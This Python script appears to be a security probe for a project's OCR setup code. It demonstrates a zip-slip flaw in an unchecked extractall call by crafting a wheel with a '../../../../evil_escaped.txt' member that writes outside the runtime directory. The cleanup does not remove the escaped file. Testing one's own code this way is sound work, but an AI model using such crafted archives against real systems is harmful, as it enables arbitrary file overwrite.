"""Probe 10: zip-slip in ocr_env._run_inner -> z.extractall(RUNTIME_DIR).

A wheel whose member name escapes the target directory writes files outside
RUNTIME_DIR.  The wheel is fetched from PyPI in the real code path, but the
download source is an arbitrary URL and the md5 is only checked when the
plan carries one.
"""
import shutil
import sys
import tempfile
import zipfile
from pathlib import Path

ROOT = r"D:\Deskface\软件开发"
sys.path.insert(0, ROOT)
sys.stdout.reconfigure(encoding="utf-8")

from campus_planner import ocr_env  # noqa: E402

work = Path(tempfile.mkdtemp(prefix="zipslip_"))
outside = work / "outside"
runtime = work / "ocr_runtime"
outside.mkdir()
ocr_env.RUNTIME_DIR = runtime
runtime.mkdir(parents=True)

evil = work / "evil-1.0-py3-none-any.whl"
with zipfile.ZipFile(evil, "w") as z:
    z.writestr("../../../../evil_escaped.txt", "PWNED\n")
    z.writestr("normal_ok.txt", "ok\n")

with zipfile.ZipFile(evil) as z:
    print("members:", z.namelist())
    # what the code does today:
    z.extractall(runtime)

escaped = list(work.rglob("evil_escaped.txt")) + list(work.parent.glob("evil_escaped.txt"))
print("escaped files found:", [str(p) for p in escaped])
print("runtime tree:", sorted(str(p.relative_to(runtime)) for p in runtime.rglob("*")))

shutil.rmtree(work, ignore_errors=True)
